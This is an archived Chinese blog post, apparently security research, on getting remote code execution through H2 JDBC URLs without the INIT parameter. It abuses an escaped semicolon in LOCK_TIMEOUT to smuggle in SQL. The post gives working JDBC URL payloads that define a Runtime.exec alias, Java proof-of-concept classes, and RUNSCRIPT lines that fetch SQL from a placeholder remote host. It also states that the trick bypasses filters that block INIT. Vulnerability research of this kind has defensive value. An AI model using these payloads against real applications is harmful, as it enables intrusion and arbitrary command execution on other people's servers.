---
title: H2 JDBC URL 无需参数 INIT 执行代码的方法
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2026/06/24/h2-jdbc-url-%E6%97%A0%E9%9C%80%E5%8F%82%E6%95%B0-init-%E6%89%A7%E8%A1%8C%E4%BB%A3%E7%A0%81%E7%9A%84%E6%96%B9%E6%B3%95
published_at: '2026-06-24'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 看 H2 底层代码的时候发现了一个很有趣的 trick，除了下面这个我们熟知的用 INIT 指定 SQL 语句…
license: 版权归原作者所有
content_hash: sha256:8c5ec6b5a90f2b2a4a80685ad6415867b1b539a208ede1189dce78394b3c510a
---

> **原文标题**：H2 JDBC URL 无需参数 INIT 执行代码的方法
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2026/06/24/h2-jdbc-url-%E6%97%A0%E9%9C%80%E5%8F%82%E6%95%B0-init-%E6%89%A7%E8%A1%8C%E4%BB%A3%E7%A0%81%E7%9A%84%E6%96%B9%E6%B3%95>
> **发布日期**：2026-06-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

看 H2 底层代码的时候发现了一个很有趣的 trick，除了下面这个我们熟知的用 INIT 指定 SQL 语句执行 Java 代码的经典 POC ：

```
jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=CREATE ALIAS EXEC AS 'void cmd_exec(String cmd) throws java.lang.Exception {Runtime.getRuntime().exec(cmd)\\;}'\\;CALL EXEC ('calc')\\;
```

```
jdbc:h2:mem:testdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM 'http://xxxxxx:50025/poc.sql'
```

其实还有一种办法能不使用参数 INIT 也 RCE，而这个问题之所以发生有点像 SQL 注入，是 H2 驱动底层代码写的有点问题

`ConnectionInfo` 解析 URL 参数之后会打开 Database / Session，而在 `openSession` 这里有一个处理逻辑，建立连接的阶段允许字面量，对于除了在之前就预先处理过的 `PAGE_SIZE`、`MV_STORE` 等 `DbSettings` 值以外，对于剩下的参数会去看它是不是「简单标识符」：

- 不是 → 只有 `TIME ZONE` 特殊处理（加 SQL 引号），别的直接抛错
- 是（`LOCK_TIMEOUT`、`SCHEMA` )等：用 SET 加上 value 原样拼上去，不加引号、不转义，以在连接过程中对参数值进行初始化

![](./images/01.webp)

而在后面，我们这个拼好的 `SET xx=xx` 就被 `prepareLocal` 直接当作 SQL 语句执行了

![](./images/02.webp)

这就是很典型的注入类问题，H2 URL 的语法里用分号分割不同的属性，但也允许用反斜杠对分号进行注释，因此对于一个类似 `LOCK_TIMEOUT=0\;xxxxxxxx;`的代码，它会认为 `0\;xxxxxxxx;` 是前面这个参数 `LOCK_TIMEOUT` 的值，而在后面 SQL 引擎解析的时候会忽略反斜杠，所以最后执行的内容就变成了 `LOCK_TIMEOUT=0` 以及后面跟的 `xxxxxxxx`，所以最终的 POC 很简单，就是在 `LOCK_TIMEOUT=0\`; 后面跟代码让他执行即可：

```
package JDBC;

import java.sql.Connection;
import java.sql.DriverManager;

public class H2RCE_special {
    public static void main(String[] args) throws Exception {
        String url = "jdbc:h2:mem:calc;LOCK_TIMEOUT=0\\;CREATE ALIAS CMD AS 'void x(String c) throws Exception{Runtime.getRuntime().exec(c)\\;}'\\;CALL CMD('calc')";
        Connection conn = DriverManager.getConnection(url);

    }
}
```

![](./images/03.webp)

从我的经验来看，大部分的开发者还是直接拦的 INIT，这个 trick 应该可以绕不少防护

当然，用 RUNSCRIPT 远程加载 sql 文件也是可行的：

```
CREATE ALIAS CMD AS 'void x(String c) throws Exception{Runtime.getRuntime().exec(c);}';
CALL CMD('calc');
```

```
package JDBC;

import java.sql.Connection;
import java.sql.DriverManager;

public class H2RCE_special {
    public static void main(String[] args) throws Exception {
//        String url = "jdbc:h2:mem:calc;LOCK_TIMEOUT=0\\;CREATE ALIAS CMD AS 'void x(String c) throws Exception{Runtime.getRuntime().exec(c)\\;}'\\;CALL CMD('calc')";
        String url = "jdbc:h2:mem:calc;LOCK_TIMEOUT=0\\;RUNSCRIPT FROM 'http://127.0.0.1:6666/poc.sql';";
        Connection conn = DriverManager.getConnection(url);

    }
}
```

![](./images/04.webp)
